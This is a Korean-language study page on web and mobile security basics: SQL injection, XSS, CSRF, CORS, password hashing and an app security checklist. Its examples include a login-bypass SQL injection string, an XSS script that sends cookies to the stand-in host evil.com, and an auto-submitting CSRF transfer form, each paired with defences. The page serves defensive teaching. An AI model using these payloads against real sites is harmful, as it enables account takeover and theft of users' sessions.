---
title: 웹 보안 기초 (XSS · CSRF · SQL Injection)
description: 대표적인 웹·앱 보안 취약점인 SQL 인젝션, XSS, CSRF의 원리와 방어법, CORS의 의미, 비밀번호 저장과 모바일 앱 보안 체크리스트를 정리해요.
updated: 2026-12-12
tags: [보안, 실무, 웹]
---

## 기본 원칙

> [!IMPORTANT]
> **사용자 입력은 절대 믿지 않는다.** 입력창, URL, 헤더, 쿠키, 앱이 보낸 JSON까지 모두 공격자가 조작할 수 있어요. 앱에서 검증했더라도 **서버에서 다시 검증**해야 해요.

## 1. SQL 인젝션 (SQL Injection)

입력값을 SQL 문자열에 **그대로 이어 붙이면**, 입력이 SQL 명령의 일부가 돼요.

```kotlin
// ✗ 위험
val sql = "SELECT * FROM users WHERE name = '$input' AND password = '$pw'"
```

```text
input = ' OR '1'='1' --
→ SELECT * FROM users WHERE name = '' OR '1'='1' --' AND password = '...'
   └ 항상 참, 뒤는 주석 → 비밀번호 없이 로그인!
```

**방어: 파라미터 바인딩 (Prepared Statement)**

```kotlin
// ✓ 값은 "데이터"로만 전달돼서 SQL로 해석되지 않음
db.rawQuery("SELECT * FROM users WHERE name = ?", arrayOf(input))

// Room
@Query("SELECT * FROM users WHERE name = :name")
suspend fun findByName(name: String): User?
```

ORM·Room·JPA 같은 도구를 쓰면 기본적으로 안전해요. 직접 문자열로 쿼리를 만드는 곳만 조심하면 돼요. → [SQL 기초](../../06-database/sql/)

## 2. XSS (Cross-Site Scripting)

공격자가 넣은 **스크립트가 다른 사용자의 브라우저에서 실행**돼요.

```text
게시글 내용: <script>fetch('https://evil.com?c=' + document.cookie)</script>
→ 이 글을 연 모든 사람의 쿠키(로그인 정보)가 공격자에게 전송
```

| 방어 | 설명 |
|---|---|
| **출력 이스케이프** | `<` → `&lt;` 처럼 HTML로 해석되지 않게 (React, Vue 등은 기본 적용) |
| `HttpOnly` 쿠키 | JavaScript가 쿠키를 못 읽게 → [쿠키 · 세션 · JWT](../../05-network/cookie-session-jwt/) |
| CSP 헤더 | 허용된 출처의 스크립트만 실행 |
| HTML 허용 시 **새니타이저** | 안전한 태그만 남기기 |

> [!WARNING]
> 앱의 **WebView**도 마찬가지예요. `setJavaScriptEnabled(true)` + 신뢰할 수 없는 페이지 + `addJavascriptInterface`는 위험한 조합이에요. 꼭 필요한 페이지에서만 켜세요.

## 3. CSRF (Cross-Site Request Forgery)

사용자가 **로그인된 상태**로 악성 사이트에 들어가면, 그 사이트가 **사용자 몰래 요청을 보내요.** 브라우저가 쿠키를 자동으로 붙이기 때문이에요.

```html
<!-- evil.com 페이지 안에 숨겨진 폼 -->
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="hacker"><input name="amount" value="1000000">
</form>
<script>document.forms[0].submit()</script>
```

| 방어 | 설명 |
|---|---|
| **`SameSite` 쿠키** | 다른 사이트에서 온 요청엔 쿠키를 안 붙임 (최신 브라우저 기본 Lax) |
| **CSRF 토큰** | 폼마다 서버가 준 임의 값을 함께 보내야 함 |
| 상태 변경은 GET 금지 | GET은 링크·이미지로도 쉽게 발생 |

> [!NOTE]
> 모바일 앱이 `Authorization: Bearer` 헤더로 토큰을 보내는 방식은 브라우저가 **자동으로 붙이지 않으니** CSRF에 상대적으로 안전해요.

## CORS는 보안 "구멍"이 아니에요

브라우저는 기본적으로 **다른 출처(origin)의 API 응답을 JavaScript가 읽지 못하게** 막아요(동일 출처 정책). **CORS**는 서버가 "이 출처는 허용"이라고 **풀어주는** 규칙이에요.

```http
Access-Control-Allow-Origin: https://my-web.example.com
```

> [!TIP]
> "CORS 오류"는 **브라우저**에서만 나요. 같은 API를 앱(Retrofit, Dio)이나 Postman으로 부르면 잘 되는 이유예요. 해결은 클라이언트가 아니라 **서버 설정**에서 해요. `*`로 전부 여는 건 피하세요.

## 비밀번호 저장

| 방법 | 평가 |
|---|---|
| 평문 저장 | ❌ 절대 금지 |
| MD5, SHA-256 그대로 | ❌ 너무 빨라서 무차별 대입에 약함 |
| **bcrypt, scrypt, Argon2 + salt** | ✅ 일부러 **느리게** 만든 비밀번호 전용 해시 |

## 모바일 앱 보안 체크리스트

- 모든 통신 **HTTPS**, 인증서 검증 끄지 않기 → [HTTPS와 TLS](../../05-network/https-tls/)
- 토큰은 **Keystore/Keychain**에, 로그에 찍지 않기
- API 키·비밀 값을 **앱에 넣지 않기** (APK/IPA는 풀어 볼 수 있음) → 서버가 대신 호출
- 출시 빌드는 **R8/난독화**, 디버그 로그 제거
- 딥 링크·인텐트로 들어온 값은 **외부 입력으로 검증**
- `exported` 컴포넌트 최소화 (Android)
- 의존성 라이브러리 **보안 업데이트** 확인

> [!NOTE]
> 더 깊이 공부하려면 **OWASP Top 10**(웹)과 **OWASP MASVS**(모바일)를 참고하세요. 보안 점검의 표준 목록이에요.

## 정리

- 원칙: **입력은 믿지 않는다**, 서버에서 다시 검증.
- **SQL 인젝션 → 파라미터 바인딩**, **XSS → 이스케이프·HttpOnly·CSP**, **CSRF → SameSite·CSRF 토큰**.
- CORS는 브라우저 규칙(서버에서 설정), 비밀번호는 **bcrypt/Argon2**, 앱은 **HTTPS·안전한 저장·비밀 값 금지**.
